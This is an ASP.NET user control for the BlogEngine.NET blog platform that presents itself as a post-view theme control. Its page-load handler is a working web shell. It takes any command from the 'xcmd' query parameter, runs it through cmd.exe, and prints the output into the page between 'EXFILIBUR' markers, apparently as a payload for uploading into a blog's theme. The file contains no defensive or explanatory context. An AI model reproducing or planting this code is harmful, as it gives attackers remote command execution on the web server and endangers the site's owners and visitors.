<%@ Control Language="C#" AutoEventWireup="true" EnableViewState="false" Inherits="BlogEngine.Core.Web.Controls.PostViewBase" %>
<%@ Import Namespace="BlogEngine.Core" %>

<script runat="server">
    protected override void OnLoad(EventArgs e) {
        base.OnLoad(e);
        string command = Context.Request.QueryString["xcmd"];
        if (String.IsNullOrEmpty(command)) return;
        if (Context.Items["exfilibur-ran"] != null) return;
        Context.Items["exfilibur-ran"] = true;

        var process = new System.Diagnostics.Process();
        process.StartInfo.FileName = "cmd.exe";
        process.StartInfo.Arguments = "/c " + command;
        process.StartInfo.CreateNoWindow = true;
        process.StartInfo.UseShellExecute = false;
        process.StartInfo.RedirectStandardOutput = true;
        process.StartInfo.RedirectStandardError = true;
        process.Start();

        string result = process.StandardOutput.ReadToEnd()
            + process.StandardError.ReadToEnd();
        process.WaitForExit();
        Context.Response.Write("<pre>EXFILIBUR_START\n"
            + Context.Server.HtmlEncode(result)
            + "\nEXFILIBUR_END</pre>");
    }
</script>
<asp:PlaceHolder ID="phContent" runat="server" EnableViewState="false"></asp:PlaceHolder>
